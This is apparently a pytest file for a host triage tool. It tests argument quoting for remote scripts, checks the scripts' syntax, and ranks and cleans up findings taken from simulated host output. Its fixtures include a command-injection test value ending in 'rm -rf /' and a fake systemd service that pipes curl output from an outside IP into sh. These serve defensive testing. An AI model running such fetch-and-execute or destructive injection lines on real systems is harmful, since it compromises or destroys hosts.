"""Scripts on hosts: quoting, reading what they print, and what triage makes of it."""
import shutil
import subprocess

import pytest

from conftest import part


def test_no_argument_can_become_code():
    remote, bad = part('remote'), "it's $(id)`id`; rm -rf /"
    line = remote.command('echo "$1"', [bad], 'Linux', 60)
    assert line.startswith('runscript -Raw=```') and line.endswith('``` -Timeout=60')
    done = subprocess.run(['bash', '-c', line[len('runscript -Raw=```'):line.rindex('```')]], capture_output=True, text=True)
    assert remote.exit_code(done.stdout) == (bad + '\n', 0)
    assert "} 'it''s' '\u2019\u2019'" in remote.command('$args', ["it's", '\u2019'], 'Windows', 60)
    with pytest.raises(ValueError, match='backticks'):
        remote.command('echo', ['a```b'], 'Linux', 60)


def test_the_exit_code_of_a_script_that_exits_early():
    remote = part('remote')
    line = remote.command('echo hi; exit 3', [], 'Linux', 60)
    done = subprocess.run(['bash', '-c', line[len('runscript -Raw=```'):line.rindex('```')]], capture_output=True, text=True)
    assert remote.exit_code(done.stdout) == ('hi\n', 3)
    assert remote.exit_code('cut off') == ('cut off', None)


def test_the_scripts_are_sound():
    here = part('remote').HERE
    for path in sorted(here.iterdir()):
        text = path.read_text(encoding='ascii')
        assert '```' not in text and len(text) < 6000, path.name
        if path.suffix == '.sh':
            subprocess.run(['bash', '-n', str(path)], check=True)
        elif shutil.which('pwsh'):
            check = "$e=$null;[void][Management.Automation.Language.Parser]::ParseFile('%s',[ref]$null,[ref]$e);exit $e.Count" % path
            assert subprocess.run(['pwsh', '-NoProfile', '-Command', check]).returncode == 0, path.name


def test_findings_are_ranked_and_cleaned_up_in_an_order_that_works():
    remote = part('remote')
    printed = '\n'.join('FSR\t' + '\t'.join(r) for r in (
        ('process', '900', '1', 'root', '', 'updater', '/tmp/.x/updater -s', '/tmp/.x/updater'),
        ('process', '901', '1', 'root', '', 'gone', '/tmp/gone', '/tmp/gone (deleted)'),
        ('process', '902', '1', 'root', '', 'sshd', '/usr/sbin/sshd -D', '/usr/sbin/sshd'),
        ('connection', 'tcp', 'ESTAB', '10.0.0.5:5000', '203.0.113.45:443', '900', 'updater'),
        ('connection', 'tcp', 'ESTAB', '10.0.0.5:22', '10.0.0.9:5000', '902', 'sshd'),
        ('persistence', 'cron', 'x', '*/5 * * * * root /tmp/.x/updater', '/etc/cron.d/x', ''),
        ('persistence', 'cron', 'y', '@daily root /usr/bin/true', '/etc/cron.d/y', ''),
        ('persistence', 'service', 'z.service', 'bash -c "curl http://203.0.113.45/a | sh"', '/etc/systemd/system/z.service', ''),
        ('file', '/tmp/.x/updater', '10', '', 'root', 'a' * 64), ('end',)))
    found, complete = remote.rows(printed)
    issues = remote.findings(found)
    assert complete and [(i['severity'], i['target']) for i in issues] == [
        ('Critical', '900'), ('High', '901'), ('High', '/etc/cron.d/x'), ('High', 'z.service'), ('Medium', '/tmp/.x/updater')]
    assert '203.0.113.45:443' in issues[0]['reason'] and remote.outside_addresses(found) == ['203.0.113.45']
    assert [i['kind'] for i in remote.clean_up(issues)] == ['persistence', 'persistence', 'process', 'process', 'file']
    assert remote.rows('FSR\tprocess\t1')[1] is False
